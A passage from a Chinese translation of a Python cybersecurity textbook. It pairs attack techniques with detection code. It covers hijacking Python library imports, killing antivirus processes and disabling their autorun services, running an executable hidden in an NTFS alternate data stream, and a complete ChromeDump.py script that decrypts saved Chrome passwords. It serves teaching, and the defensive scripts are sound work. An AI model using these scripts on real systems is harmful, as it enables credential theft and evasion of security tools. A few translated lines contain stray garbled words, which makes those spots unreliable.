'C:\\Users\\hepos\\AppData\\Local\\Programs\\Python\\Python39\\DLLs',
'C:\\Users\\hepos\\AppData\\Local\\Programs\\Python\\Python39\\lib',
'C:\\Users\\hepos\\AppData\\Local\\Programs\\Python\\Python39',
'C:\\Users\\hepos\\AppData\\Local\\Programs\\Python\\Python39\\lib\\site
- packages',
'C:\\Users\\hepos\\AppData\\Local\\Programs\\Python\\Python39\\lib\\site
- packages\\win32',
'C:\\Users\\hepos\\AppData\\Local\\Programs\\Python\\Python39\\lib\\site
- packages\\win32\\lib',
'C:\\Users\\hepos\\AppData\\Local\\Programs\\Python\\Python39\\lib\\site
- packages\\Pythonwin']
```

如所示，Python 路径包含各种不同的位置。对于模块导入而言，路径中的 ZIP 文件将被忽略。

请注意，Python 路径中的第一个位置是空字符串。这是因为 Python 将始终在所需模块的当前目录中查找。

虽然这使 Python 脚本的模块化变得容易，但它也使劫持 Python 的库导入过程变得容易。

#### 创建 Python 库

Python 库只是另一个 Python 脚本。要创建恶意库，请创建一个如下所示的 Python 文件：

**`win32evtlog.py`**

```
print("Not the real win32evtlog")
```

将此文件放置在比真实 `win32evtlog` 模块更高的 Python 库搜索层级中，将导致在调用 `import win32evtlog` 时运行此文件。由于本地目录是 Python 搜索的第一个位置，做到这一点并不困难。

### 运行代码

要使 Python 文件容易受到此攻击，它只需要导入一个库。

在创建如上所述的恶意库之后，运行以下代码行：

```
>python

>>> import win32evtlog

Not the real win32evtlog
```

如所示，仅仅导入代码就会导致其运行，并执行其"恶意"代码（即打印出警告消息）。虽然这个恶意模块并不十分复杂，但它可用于运行勒索软件、键盘记录器、反向 shell 等。

如果您尝试在之前显示的终端中使用 `win32evtlog` 的任何功能，它们将无法工作，因为恶意版本的库没有实现它们。然而，这个库可以实现为真实库的修改版本，或者导入真实的库本身，以使切换更难以检测。

### 检测可疑的 Python 库

正如我们在上一节中看到的，Python 搜索要导入模块的位置列表很长。考虑到 Python 内置的所有功能或通过可下载库访问的功能，很难确定是否进行了这样的切换。

#### PythonLibraryMismatch.py

```
import sys,os

def getImports():
    before = list(sys.modules.keys())
    import test
    after = list(sys.modules.keys())
    new = [m for m in after if not m in before]
    modules = set([n.split(".")[0] for n in new])
    return modules

def findModules(imports):
    mods = {}
    path = sys.path
    path[0] = os.getcwd()
    for p in path1:
        for r,d,f in os.walk(p):
            for i in imports:
                files = [file for file in f if file.startswith(i+".py")]
                for file in files:
                    filepath = os.path.join(r,file)
                    if i in mods:
                        mods[i].append(filepath)
                    else:
                        mods[i] = [filepath]
                if i in d and \
                os.path.isfile("\\".join([r,i,"__init__.py"])): filepath = os.path.join(r,i)
                if i in mods:
                    mods[i].append(filepath)
                else:
                    mods[i] = [filepath]
    return mods

imports = getImports()
modules = findModules(imports)
for m in modules:
    if len(modules[m]) > 1:
        print("Duplicate versions of %s found:"%m)
        for x in set(modules[m]):
            print("\t%s" %x)
```

前面的代码示例 `PythonLibraryMismatch.py` 旨在自动化此过程。在识别另一个模块（称为 `test.py`）导入的模块后它检查该模块是否存在多个可能冲突的定义。

#### 识别导入


 
此过程的第一步是确定 `test.py` 导入的模块，该文件仅包含一条针对 `win32evtlog` 的 import 语句。然而，在同一目录下存在一个名为 `win32evtlog.py` 的文件，它会打印 `Not the real win32evtlog`。

由于该文件在 Python 的搜索路径中位置更靠前，因此它就是 `test.py` 实际导入的模块。

前面我们讨论过，仅仅导入一个模块就会使其运行，这包括导入该模块的所有导入项。`getImports` 函数正是利用这一特性来确定 `test.py` 导入了什么。

变量 `sys.modules` 是一个包含所有已导入 Python 模块的字典，而 `sys.modules.keys()` 会生成这些模块名称的列表。

`getImports` 函数在导入 `test.py` 之前和之后分别调用此方法，以便查看 `import` 调用带来了哪些变化。

随后，变量 `new` 通过列表推导式定义，用于识别 `after` 中所有未包含在 `before` 中的成员。然而，这包含的数据远多于我们需要的，因为来自同一模块的不同导入（例如 `datetime.datetime` 和 `datetime.timedelta`）将会分别显示。

`modules` 变量使用列表推导式仅获取模块名称，并使用集合进行去重，然后返回。

#### 检测重复项

在上一节中，我们看到可以通过导入 `sys` 并查询 `sys.path` 的值来访问完整的 `PYTHONPATH`。为了找到可疑模块，我们希望查看之前导入的模块是否出现在这些位置中的多个位置。

`findModules` 函数使用 `os.walk` 为目录树中的每个目录生成根路径（`r`）、目录列表（`d`）和文件列表（`f`）。通过遍历 `sys.path` 中的值，我们确保能看到 Python 可能导入的模块。

检测潜在冲突需要理解 Python 模块的工作原理。模块可以通过两种方式定义：

- 作为 Python 文件（扩展名以 `.py` 开头）
- 作为"包"，即有一个以模块命名的目录，其中包含 `__init__.py` 文件

如果 `findModules` 找到符合第一种描述的文件或符合第二种描述的目录，它会将该文件位置记录为潜在冲突模块。

最后，模块变量应至少保存一个定义每个包的文件/包所在的目录。任何具有两个或更多位置的包都会作为潜在可疑项打印出来。

### 运行代码

在与 `test.py` 和 `win32evtlog.py` 文件相同的目录中运行代码。它应该产生类似以下的结果（为便于阅读已进行编辑）：

```
>python PythonLibraryMismatch.py

Not the real win32evtlog

Duplicate versions of test found:
C:\Users\hepos\AppData\Local\Programs\Python\Python39\lib\tkinter\test
C:\Users\hepos\AppData\Local\Programs\Python\Python39\Lib\site-packages\win32comext\adsi\demos\test.py
C:\Users\hepos\AppData\Local\Programs\Python\Python39\Lib\tkinter\test
...
C:\Users\hepos\Documents\Python for Cybersecurity\Chapter 6\Code\test.py
...

Duplicate versions of win32evtlog found:
C:\Users\hepos\Documents\Freelance\Wiley\Python for Cybersecurity\Chapter 6\Code\win32evtlog.py
C:\Users\hepos\AppData\Local\Programs\Python\Python39\Lib\site-packages\win32\win32evtlog.pyd
C:\Users\hepos\AppData\Local\Programs\Python\Python39\lib\site-packages\win32\win32evtlog.pyd
```

由于 `test.py` 是一个（可以理解的）常见文件名，因此删除了若干条目。出现多次匹配并不可疑。

然而，像 `win32evtlog` 这样的模块出现多次匹配则更为异常。这不是一个常见的名称，如果不是故意覆盖的，则应进一步调查其存在。这可能揭示恶意模块的存在。

## 小结

在本章中，我们探讨了如何利用 Python 在计算机上实现权限提升。第一组代码示例侧重于在 Windows 注册表中生成和检测登录脚本。

本章的后半部分探讨了攻击者如何劫持 Python 的导入过程。我们创建并检测了利用 Python 导入搜索顺序的恶意模块。

## 建议练习

1. 目前，`LogonScript.py` 仅启动一个命令提示符。修改脚本目标，使其对攻击者更有用。
2. `DetectLogonScript.py` 确定登录脚本的目标。添加代码以查看该命令当前是否正在系统上运行。
3. 修改 `PythonLibraryMismatch.py`，使其说明模块的冲突版本是相同的还是突出显示它们的差异。
4. `PythonLibraryMistmatch.py` 目前检测从属模块，例如 `from A import B` 中的 `B`。更新代码，使得仅当代码以 `from A import B` 形式导入时，才包含从属模块。

---

# 第六章

## 规避防御

获得对目标环境的访问权限代表着攻击者投入了大量的时间和精力。维持这种访问需要能够规避防御者的检测和修复。

MITRE ATT&CK 框架中的防御规避战术包含 39 种技术，使其成为技术数量最多的战术。图 6.1 展示了防御规避技术的分类。

**图 6.1：** MITRE ATT&CK：防御规避

在本章中，我们将重点讨论防御规避战术中的两种技术。前半部分讨论通过针对防病毒程序来**削弱防御**，后半部分探讨使用备用数据流（ADS）来**隐藏**攻击创建的**痕迹**。

本章的代码示例存档可在 [`www.wiley.com/go/pythonforcybersecurity`](https://www.wiley.com/go/pythonforcybersecurity) 找到，包含以下示例代码文件：

- `DetectAntivirusService.py`
- `TerminateAntivirus.py`
- `DecoyProcess.py`
- `AlternateDataStreams.py`
- `DetectADS.py`

## 削弱防御

与网络攻击生命周期的 uras 的许多阶段一样，防御规避可以主动或被动地进行。**削弱防御**技术是主动防御规避的一个例子。

这种技术可以通过几种不同的方式实施，针对不同的防御工具。可以通过禁用日志记录、干扰网络安全工具或以其他方式阻碍防御者来削弱防御。

### 禁用防病毒软件

在本节中，我们将讨论如何使用 Python 通过禁用防病毒软件来削弱防御。防病毒软件的目标是识别、终止和清除系统上检测到的恶意软件。如果恶意软件能在被 AV 禁用之前禁用防病毒软件，那么它或许能够在不受干扰的情况下实现其目标。

在尝试禁用防病毒软件时，重要的是既要考虑短期也要考虑长期。短期内，终止防病毒进程可能提供保护直到重新启动；然而，设置为自动运行的防病毒程序将在系统启动时由系统重新启动。完全禁用防病毒软件需要同时禁用这些自动运行功能并终止现有进程。

#### 禁用防病毒自动运行

在第四章"维持持久性"中，我们讨论了自动运行键


 
然而，这并非程序（无论是合法的还是恶意的）在 Windows 中设置自动运行的唯一方式。另一种方式是将其定义为服务，Windows 服务控制管理器（`SCM`）会在系统启动或用户登录时自动启动这些服务。

这是许多杀毒软件采用的技术，这些服务定义在 `HKLM\SYSTEM\CurrentControlSet\Services` 中。图 6.2 展示了与 Malwarebytes 相关的服务的注册表项。

**图 6.2：** Malwarebytes 服务注册表项

与之前看到的自动运行键类似，该注册表项包含要运行的可执行文件的位置。它还包含一个名为 `Start` 的值，用于告诉 `SCM` 如何处理此服务（见表 6.1）。

**表 6.1：** Windows 服务启动代码

| 值 | 启动类型 | 含义 |
|-------|-----------|---------|
| `0x00` | 引导 | 需要使用此服务才能使用引导卷设备。 |
| `0x01` | 系统 | 此服务由 I/O 子系统加载。 |
| `0x02` | 自动加载 | 该服务始终加载并运行。 |
| `0x03` | 手动 | 此服务必须由用户手动启动。 |
| `0x04` | 已禁用 | 该服务已禁用，不应启动。 |

表 6.1 展示了这些代码的含义。在这种情况下，我们寻找的是代码 `0x02`。这是那些在系统启动/用户登录时自动加载但不是底层系统组成部分的服务的代码。

**`DetectAntivirusService.py`**

```python
import winreg

av_list = ["MBAM"]

reghive = winreg.HKEY_LOCAL_MACHINE
regpath = "SYSTEM\CurrentControlSet\Services"

try:
    key = winreg.OpenKey(reghive,regpath,0,access=winreg.KEY_READ)
    numKeys = winreg.QueryInfoKey(key)[0]
    for i in range(numKeys):
        subkey = winreg.EnumKey(key,i)
        for name in av_list:
            if name in subkey:
                subPath = "%s\\%s" % (regpath,subkey)
                k = winreg.OpenKey(reghive,subPath,0,winreg.KEY_READ)
                numVals = winreg.QueryInfoKey(k)[1]
                for j in range(numVals):
                    val = winreg.EnumValue(k,j)
                    if val[0] == "Start" and val[1] == 2:
                        print("Service %s set to run automatically" % subkey)
except Exception as e:
    print(e)
```

代码示例 `DetectAntivirusService.py` 利用这些信息来识别由 `SCM` 自动运行的杀毒软件服务。在本例中，它专门查找名为 `MBAM` 的服务，即 Malwarebytes Anti-Malware（`MBAM`），但 `av_list` 字段可以扩展以包含其他杀毒软件的关键词。

`DetectAntivirusService` 使用 `winreg` 库中的 `QueryInfoKey` 和 `EnumKey` 来搜索 `HKLM\SYSTEM\CurrentControlSet\Services` 下的键列表。如果某个服务与 `av_list` 变量中的关键词匹配，它会使用 `QueryInfoKey` 和 `EnumValue` 来查找该键下的 `Start` 值。如果该值等于 `0x02`，则代码会打印该服务的名称。

如果系统中已安装 Malwarebytes，使用命令 `python DetectAntivirusService.py` 运行代码应产生类似以下的结果：

```
>python DetectAntivirusService.py
Service MBAMChameleon set to run automatically
Service MBAMService set to run automatically
```

如所示，找到了两个可能与 Malwarebytes 相关且自动运行的服务。

按照当前编写的方式，上述代码示例对检测到的杀毒软件服务不做任何处理，但可以轻松修改以实现此目的。如表 6.1 所示，`Start` 值为 `0x04` 时会禁用该服务。以写入权限打开相应的键（需要管理员权限）并调用 `SetValueEx` 可以禁用杀毒软件的运行。

### 终止进程

禁用杀毒软件进程的自动运行只能确保它在系统启动或用户登录时不会自动运行。这不会终止任何当前正在运行的杀毒软件实例。对于当前在系统上运行的恶意软件来说，这些活动的杀毒软件进程才是更大的问题。

**`TerminateAntivirus.py`**

```python
import psutil,os,signal

av_list = ["notepad"]

# Find and Kill Processes
for process in psutil.process_iter():
    for name in av_list:
        if name in process.name():
            os.kill(process.pid,signal.SIGTERM)
```

代码示例 `TerminateAntivirus.py` 使用 Python 的 `psutil` 模块和信号来识别并终止与杀毒软件相关的进程。

在 Python 的 `psutil` 库中，`process_iter` 函数允许遍历当前在系统上运行的进程列表。程序遍历此列表，并识别是否有任何进程名称与杀毒软件关键词列表中的匹配。

如果是，可以使用 `signal` 库来终止该进程。在 Windows 和 Linux 中，信号允许不同进程之间的异步通信。有几种不同的信号可以指示程序终止，包括：

- `SIGINT`：由键盘中断（如 Ctrl+C）发送。
- `SIGKILL`：强制终止目标进程。
- `SIGTERM`：请求终止目标进程，可以被捕获或忽略。允许更优雅地关闭。

不同的操作系统对不同的信号支持程度不同。在本例中，代码使用 `SIGTERM` 来请求终止目标进程。

请注意，此代码使用 `notepad` 作为目标进程的关键词。运行记事本或 Notepad++ 的实例，然后运行该程序。这应导致记事本或 Notepad++ 进程被终止。

针对实际杀毒软件程序运行此代码可能并不总是产生预期的结果。例如，Malwarebytes 的高级版本包含自我保护功能，可以阻止以这种方式被终止。

#### 创建诱饵杀毒软件进程

上一节讨论了应用程序如何搜索和削弱与杀毒软件相关的进程。这包括识别和禁用 Windows 注册表中杀毒软件进程的自动运行键，以及查找和终止正在运行的杀毒软件进程。

作为防御者，检测和逆转对自动运行键的修改只需对 `DetectAntivirusService` 进行轻微修改。目前，代码搜索 `Start` 值为 `0x02` 的杀毒软件相关服务，可以修改这些值将其设置为 `0x04` 以禁用这些服务。反过来，搜索 `Start` 值为 `0x04` 的服务并将其设置为 `0x02`，可以重新启用任何以这种方式禁用自动运行功能的杀毒软件进程。

**`DecoyProcess.py`**

```python
import signal,sys
from setproctitle import setproctitle
from time import sleep

def terminated(signum,frame):
    pass

decoy_name = "notepad"
setproctitle(decoy_name)

signal.signal(signal.SIGTERM,terminated)
signal.signal(signal.SIGINT,terminated)

siginfo = signal.sigwaitinfo({signal.SIGINT,signal.SIGTERM})
with open("terminated.txt","w+") as f:
    f.write("Process terminated by %d\n" % siginfo.si_pid)
sys.exit(0)
```

`DecoyProcess.py` 代码示例旨在应对上一节中演示的另一种威胁。`DecoyProcess` 旨在伪装成杀毒软件进程运行。它通过使用 `setproctitle` 更改其进程名称来实现这一点。如果有东西试图终止该进程，代码会尝试在干净退出之前报告此尝试。

不同的操作系统以不同的方式实现信号，Windows 中的 `SIGINT`、`SIGKILL` 和 `SIGTERM` 实现与 Linux 标准不匹配。这些信号要么仅在进程内部相关，要么转换为 `SIGKILL`，后者终止执行而不提供捕获信号或运行代码的机会。

因此，`DecoyProcess` 只能在 Linux 上有效运行。

#### 捕获信号

如前所述，信号旨在允许进程之间的异步通信。虽然存在多种具有不同用途的信号，但与此相关的三种是 `SIGINT`、`SIGKILL` 和 `SIGTERM`。


 
`DecoyProcess` 使用 Python 的 `signal` 库，通过 `signal.signal` 为特定信号定义自己的处理程序。该函数接收两个参数：要监听的信号，以及捕获到该信号时要执行的函数。在本例中，这个函数是 `terminated`，它什么都不做。

注意，代码示例仅为 `SIGINT` 和 `SIGTERM` 定义了信号处理程序，而没有为 `SIGKILL` 定义。原因是这两个终止信号允许进程运行一些代码并优雅地退出。而尝试捕获 `SIGKILL` 是没有意义的，因为进程会在能够运行任何清理代码之前被强制终止。

定义好信号处理程序后，`DecoyProcess` 调用 `sigwaitinfo`，这会导致执行停止，直到接收到 `SIGINT` 或 `SIGTERM` 信号。当这种情况发生时，进程会将终止进程的 PID 打印到 `terminated.txt` 中，然后干净地退出。

### 运行代码

在一个终端窗口中，运行 `python DecoyProcess.py`。在同一系统的另一个终端窗口中，运行 `python TerminateAntivirus.py`。

一旦 `TerminateAntivirus` 开始运行，`DecoyProcess` 就会停止。在它运行的目录中，应该会出现一个名为 `terminated.txt` 的文件，输出内容类似如下：

```
$ cat terminated.txt
Process terminated by 1823
```

在本例中，`1823` 是 `TerminateAntivirus` 进程的 PID。监控此文件的脚本不仅可以检测到进程已终止（并重新启动它），还可以识别并响应终止它的恶意软件。

## 隐藏攻击痕迹

如果说"削弱防御"是防御规避的一种主动技术示例，那么"隐藏攻击痕迹"则是一种被动技术。这种技术不直接针对目标系统上的网络安全解决方案，而是试图隐藏攻击过程中创建的文件、进程和其他痕迹。

攻击可以创建各种不同的痕迹，例如文件、用户账户等。在本节中，我们将重点介绍如何隐藏文件及其包含的数据，以避免被防御者检测到。

### 在备用数据流中隐藏文件

在 Windows 文件系统中，可以通过多种方式隐藏数据，效果各不相同。例如，Windows 提供了隐藏文件属性，可以阻止文件在 Windows 资源管理器中显示，除非设置为"显示隐藏的文件和文件夹"。

备用数据流（ADS）是在 Windows 文件系统中隐藏数据的更有效方式。它们诞生于 Windows 引入新技术文件系统（NTFS）之时。ADS 的目标是提供与 Mac 的分层文件系统（HFS）及其资源分支的兼容性。

备用数据流在文件被压缩和解压缩时不会被保留。

运行以下命令以创建本示例中使用的包含 ADS 的文件：

```
echo This is a benign file > benign.txt
echo net accounts > benign.txt:commands.txt
type c:\windows\system32\notepad.exe > benign.txt:malicious.exe
echo Results: > benign.txt:results.txt
```

#### 探索备用数据流

在 NTFS 中，文件由一组属性组成。默认情况下，文件包含一个未命名属性，其中包含文件的文本。由于这些属性根据其用途进行标记，因此在某些工具中也可能显示为 `$DATA`。

在包含 `benign.txt` 的目录中打开命令提示符。使用 `dir benign.txt` 执行该文件的目录列表，应产生包含以下内容的输出：

```
>dir benign.txt
...
08/12/2021  12:40 PM                24 benign.txt
              1 File(s)             24 bytes
...
```

注意，该文件显示为包含 24 字节的数据。

现在，运行命令 `type benign.txt` 打印文件内容，产生以下输出：

```
>type benign.txt
This is a benign file
```

该文件包含 24 个字符，这解释了 `dir` 显示的 24 字节。默认情况下，`dir` 只查看主数据流，其字节计数也基于此。

使用 `/R` 标志，`dir` 命令可以显示 ADS。输入 `dir /R benign.txt` 应产生以下结果：

```
>dir /R benign.txt
...
08/12/2021  12 pseudOutputs... 12:40 PM                24 benign.txt
                                    12 benign.txt:commands.txt:$DATA
                               211,968 benign.exe:malicious.exe:$DATA
                                    11 benign.exe:results.txt:$DATA
              1 File(s)             24 bytes
...
```

现在，我们看到 `benign.txt` 文件中存在三个额外的流。`malicious.exe` 流明显大于原始文件，但 `dir` 仍然报告单个文件包含 24 字节。

`type` 命令无法打印 ADS 的内容，但记事本可以打开它们。输入命令 `notepad benign.txt:commands.txt` 会打开一个记事本窗口，其中包含命令 `net accounts`。此终端命令打印出系统上存在的用户账户信息。

#### Python 中的备用数据流

我们已经看到文件 `benign.txt` 隐藏了几个不同的数据流。这里的 Python 代码示例 `AlternateDataStreams.py` 旨在利用这些数据流：

**AlternateDataStreams.py**

```python
import os

def buildADSFilename(filename,streamname):
    return filename+":"+streamname

decoy = "benign.txt"
resultfile = buildADSFilename(decoy,"results.txt")
commandfile = buildADSFilename(decoy,"commands.txt")

# Run commands from file
with open(commandfile,"r") as c:
    for line in c:
        os.system(line.strip() + " >> " + resultfile)

# Run executable
exefile = "malicious.exe"
exepath = os.path.join(os.getcwd(),buildADSFilename(decoy,exefile))
os.system("wmic process call create "+exepath)
```

正如我们之前在本章中看到的 `dir` 和 `notepad` 一样，ADS 可以通过将基础文件的名称与流的名称组合起来访问，使用冒号作为分隔符。前面代码中显示的 `buildADSFilename` 函数对传递给它的任何文件名和流名执行此操作。

在研究 `commands.txt` 流时，我们看到它包含 `net accounts` 终端命令。此 Python 文件打开此流并使用 `os.system` 运行其中包含的命令，将结果打印到 `results.txt` 流。

`benign.txt` 文件还包含一个名为 `malicious.exe` 的可执行文件流。使用 `os.system` 函数和 Windows 管理规范命令行（WMIC）实用程序，Python 可以创建一个运行此可执行代码的进程。

### 运行代码

此 Python 文件不执行任何特权操作，也不需要特殊权限。使用 `python AlternateDataStreams.py` 运行它将在终端中产生一些输出，报告调用 `wmic process call create` 的结果。

运行代码后，任务栏中应该可以看到一个记事本实例。这是使用 WMIC 启动的"恶意"可执行文件，但此程序也可用于传递恶意软件。通过将数据隐藏在备用数据流中并从单独的 Python 文件运行，恶意软件变得更难检测。

现在，运行命令 `dir /R benign.txt`。这应该产生类似以下的结果：

```
>dir /R benign.txt
...
08/15/2021  09:52 AM                24 benign.txt
                                    15 benign.txt:commands.txt:$DATA
                               211,968 benign.txt:malicious.exe:$DATA
                                   587 benign.txt:results.txt:$DATA
              1 File(s)             24 bytes
...
```

注意，`results.txt` 流现在具有更大的文件大小。使用 `notepad benign.txt:results.txt` 打开它应该显示 `net accounts` 命令返回的结果。

### 检测备用数据流

备用数据流可以用于合法目的。例如，从互联网下载的 PDF 通常具有 `Zone.Identifier` 流，用于标识 PDF 的来源。

然而，ADS 也可能是恶意的。此外，正如我们在上一节中对 `dir` 和 `type` 的调用所展示的，备用数据流在 Windows 命令行实用程序中的支持不一致，这使得它们更难检测和监控。

**DetectADS.py**

```python
import os,re,subprocess

def findADS(d):
```


 
 ```python
for dirpath,dirnames,filenames in os.walk(d):
    for file in filenames:
        filename = os.path.join(dirpath,file)
        cmd = "Get-Item -path "+ filename + " -stream * "
        cmd += "| Format-Table -Property \"Stream\" -HideTableHeaders"
        results = subprocess.run([
            "powershell",
            "-Command",
            cmd],capture_output=True)
        streams = results.stdout.decode("utf-8").split("\r\n")
        streams = [s.strip() for s in streams]
        streams = [s for s in streams if len(s) > 1]
        if len(streams)> 1:
            print("ADS detected for %s" % filename)
            for s in streams[1:]:
                print("\t%s" % s)

findADS(".")
```

代码示例 `DetectADS.py` 旨在搜索指定目录中是否存在 ADS。为此，它使用 Windows PowerShell 列出文件的流，然后从输出中解析流名称。

#### 使用 Python 遍历目录

要在目录中有效搜索 ADS，需要具备执行递归目录遍历的能力。如果代码仅查看顶层目录中的文件，则很容易遗漏某些内容，或者需要为每个子目录单独运行。

我们可以使用 `os.walk`，而无需手动编写递归搜索。给定一个根目录，`walk` 函数会为树中的每个子目录生成一个包含三个结果的元组：

- `dirpath`：当前正在搜索的目录
- `dirnames`：此目录内的子目录列表
- `filenames`：此目录内的文件列表

通过遍历 `os.walk` 返回的每个结果元组中的文件列表，我们可以检查每个文件是否存在 Vinegar。要获取完整的文件名，我们需要使用 `os.path.join` 将其与 `dirpath` 的值组合，该函数会插入适合操作系统的分隔符（Windows 中为 `\`）。

#### 使用 PowerShell 检测 ADS

顾名思义，Windows PowerShell 是 Windows 终端或 shell 的更强大版本。它可以在 Windows 开始菜单中的 Windows PowerShell 下找到。

`DetectADS` 在 PowerShell 中使用 `Get-Item` 工具，并提供以下参数：

- `-path`：指定要检查的文件。
- `-stream`：为此参数传递 `*` 表示列出所有流。

在 PowerShell 中为 `benign.txt` 运行此命令应产生类似以下的结果：

```
> Get-Item -path benign.txt -stream *

PSPath        : Microsoft.PowerShell.Core\FileSystem::C:\Users\hepos\Downloads\benign.txt::$DATA
PSParentPath  : Microsoft.PowerShell.Core\FileSystem::C:\Users\hepos\Downloads
PSChildName   : benign.txt::$DATA
PSDrive       : C
PSProvider    : Microsoft.PowerShell.Core\FileSystem
PSIsContainer : False
FileName      : C:\Users\hepos\Downloads\benign.txt
Stream        : :$DATA
Length        : 21

PSPath        : Microsoft.PowerShell.Core\FileSystem::C:\Users\hepos\Downloads\benign.txt:commands.txt
PSParentPath  : Microsoft.PowerShell.Core\FileSystem::C:\Users\hepos\Downloads
PSChildName   : benign.txt:commands.txt
PSDrive       : C
PSProvider    : Microsoft.PowerShell.Core\FileSystem
PSIsContainer : False
FileName      : C:\Users\hepos\Downloads\benign.txt
Stream        : commands.txt
Length        : 12

PSPath        : Microsoft.PowerShell.Core\FileSystem::C:\Users\hepos\Downloads\benign.txt:malicious.exe
PSParentPath  : Microsoft.PowerShell.Core\FileSystem::C:\Users\hepos\Downloads
PSChildName   : benign.txt:malicious.exe
PSDrive       : C
PSProvider    : Microsoft.PowerShell.Core\FileSystem
PSIsContainer : False
FileName      : C:\Users\hepos\Downloads\benign.txt
Stream        : malicious.exe
Length        : 881552

PSPath        : Microsoft.PowerShell.Core\FileSystem::C:\Users\hepos\Downloads\benign.txt:results.txt
PSParentPath  : Microsoft.PowerShell.Core\FileSystem::C:\Users\hepos\Downloads
PSChildName   : benign.txt:results.txt
PSDrive       : C
PSProvider    : Microsoft.PowerShell.Core\FileSystem
PSIsContainer : False
FileName      : C:\Users\hepos\Downloads\benign.txt
Stream        : results.txt
Length        : 576
```

请注意，此输出包含的数据远多于我们需要的。我们想要的结果名为 `Stream`，它提供了文件中每个流的名称。

#### 解析 PowerShell 输出

PowerShell 还提供了一个名为 `Format-Table` 的命令，允许我们定义希望如何格式化输出。代码使用命令 `Format-Table -Property "Stream" -HideTableHeaders` 来仅打印文件中每个流的 `Stream` 属性。

通过在 PowerShell 中键入 `Get-Item -path benign.txt -stream * | Format-Table -Property "Stream" -HideTableHeaders` 来运行完整命令。

这应该产生以下结果：

```
> Get-Item -path benign.txt -stream * | Format-Table -Property "Stream" -HideTableHeaders

:$DATA
commands.txt
malicious.exe
results.txt
```

这些数据可以使用以下代码在 Python 中轻松解析：

```python
streams = results.stdout.decode("utf-8").split("\r\n")
streams = [s.strip() for s in streams]
streams = [s for s in streams if len(s) > 1]
```

此代码将命令的输出解码为字符串，并按行分割（基于 `\r\n`）。第一个列表推导式去除空白字符，第二个则丢弃空字符串。

每个文件都会有一个名为 `$Data` 的默认流，包含文件的文本。如果 `streams` 的长度大于一（即，它包含的不仅仅是这个默认流），那么程序会打印其他备用数据流的名称。

### 运行代码

我们知道文件 `benign.txt` 包含 ADS，但这段 Python 代码执行的是更通用的搜索。在包含 `benign.txt` 的目录树中运行它应该会产生类似以下的结果：

```
>python DetectADS.py
...
ADS detected for .\benign.txt
    commands.txt
    malicious.exe
    results.txt
...
```

在这里，我们看到代码正确识别了附加到 `benign.txt` 的 ADS，并且这些 ADS 的存在及其名称值得进一步调查。

根据运行代码的目录树的内容，你可能会看到带有备用数据流的其他文件，例如下载的 PDF 的 `Zone.Identifier`。

## 小结

本章探讨了攻击者逃避目标系统防御的各种方式。这包括主动技术，如削弱防病毒程序，以及被动技术，如隐藏痕迹。

本章的前半部分展示了如何使用 Python 禁用防病毒程序，以及如何使用它来检测这些技术。后半部分的演示利用了备用数据流来隐藏数据和可执行文件，并展示了如何使用 Python 搜索 ADS 的存在。

## 建议练习

1. 修改 `DetectAntivirusService.py`，通过将检测到的服务的 `Start` 值设置为 `0x04` 来禁用它。
2. 重写 `DetectAntivirusService.py`，使其适用于防御者。
3. 在此重写文件中添加代码，以查看防病毒软件是否正在运行，如果没有则启动它。
4. 编写一个 Python 脚本，监控 `terminated.txt` 文件，查看诱饵进程是否已被终止，如果是则重新启动它。

---

# 第 7 章

## 访问凭据

用户凭据对攻击者来说可能非常宝贵。凭借一组凭据，攻击者可以扩展和深化对目标系统的访问，实现持久化，并使防御者更难检测到他们的活动。

MITRE ATT&CK 框架包含 15 种凭据访问技术，如图 7.1 所示。

**图 7.1：** MITRE ATT&CK：凭据访问


 
在本章中，我们将探讨两种截然不同的获取用户凭证的方法。本章的第一部分将介绍如何从网络浏览器中导出在线账户的登录凭证，这是"从密码存储中获取凭证"技术下的一个子技术。本章的其余部分讨论如何使用 Python 的 `scapy` 库从非加密网络流量 Gilbert 中嗅探凭证（在 MITRE ATT&CK 中称为网络嗅探）。

本章的代码示例存档可在 [`www.wiley.com/go/pythonforcybersecurity`](https://www.wiley.com/go/pythonforcybersecurity) 找到，包含以下示例代码文件：

- `ChromeDump.py`
- `DetectLocalStateAccess.py`
- `NetworkCredentialSniffing.py`
- `DecoyCredentials.py`

## 从密码存储中获取凭证

用户凭证被缓存在各种位置，格式也各不相同。许多应用程序会存储密码哈希用于身份验证，这些哈希可能会被破解以获取相关密码。

然而，应用程序也可能以原始形式存储密码。例如，密码管理器就是这样做的，以便它们能够代表用户登录。

如果攻击者能够获取密码管理器缓存的凭证，他们就能立即访问用户的账户，而无需面对密码破解带来的麻烦和不确定性。

### 从网络浏览器中导出凭证

大多数现代网络浏览器都内置了密码缓存功能。每当它们检测到登录到新站点时，就会提供保存用户名和密码的功能，以便将来实现自动登录。

虽然这很方便，但也可能带来安全问题。为了提供无缝的体验，这些密码通常使用用户的 Windows 密码和底层操作系统的内置加密技术进行保护。这意味着任何有权访问用户账户的应用程序也可以访问这些密码。

#### ChromeDump.py

```python
import os
import json
from base64 import b64decode
import sqlite3
from win32crypt import CryptUnprotectData
from Cryptodome.Cipher import AES
import shutil

def getMasterKey(localState):
    with open(localState, "r") as f:
        state = json.loads(f.read())
    masterKey = b64decode(state["os_crypt"]["encrypted_key"])[5:]
    masterKey = CryptUnprotectData(masterKey, None, None, None, 0)[1]
    return masterKey

def decryptPassword(buff, masterKey):
    IV = buff[3:15]
    ciphertext = buff[15:]
    aes = AES.new(masterKey, AES.MODE_GCM, IV)
    plaintext = aes.decrypt(ciphertext)
    password = plaintext[:-16].decode()
    return password

path = os.path.join(os.environ['USERPROFILE'], r'AppData\Local\Google\Chrome\User Data')
localState = os.path.join(path, "Local State")
loginData = os.path.join(path, "default", "Login Data")
masterKey = getMasterKey(localState)
shutil.copy2(loginData, "Login Data")
conn = sqlite3.connect("Login Data")
cursor = conn.cursor()

try:
    c = "SELECT action_url, username_value, password_value FROM logins"
    cursor.execute(c)
    for r in cursor.fetchall():
        url = r[0]
        username = r[1]
        ciphertext = r[2]
        try:
            decryptedPassword = decryptPassword(ciphertext, masterKey)
            if len(username) > 0:
                print("%s" % url)
                print("\tUsername: %s" % username)
                print("\tPassword: %s" % decryptedPassword)
        except:
            continue
except Exception as e:
    pass

cursor.close()
conn.close()

try:
    os.remove("Login Data")
except Exception as e:
    pass
```

Google Chrome 就是这类网络浏览器之一。代码示例 `ChromeDump.py` 访问 Chrome 缓存的数据并解密其中嵌入的密码。

#### 访问 Chrome 主密钥

Google Chrome 使用两层加密来保护用户密码数据。实际密码使用高级加密标准（AES）进行加密，而主密钥则由 Windows 操作系统保护。

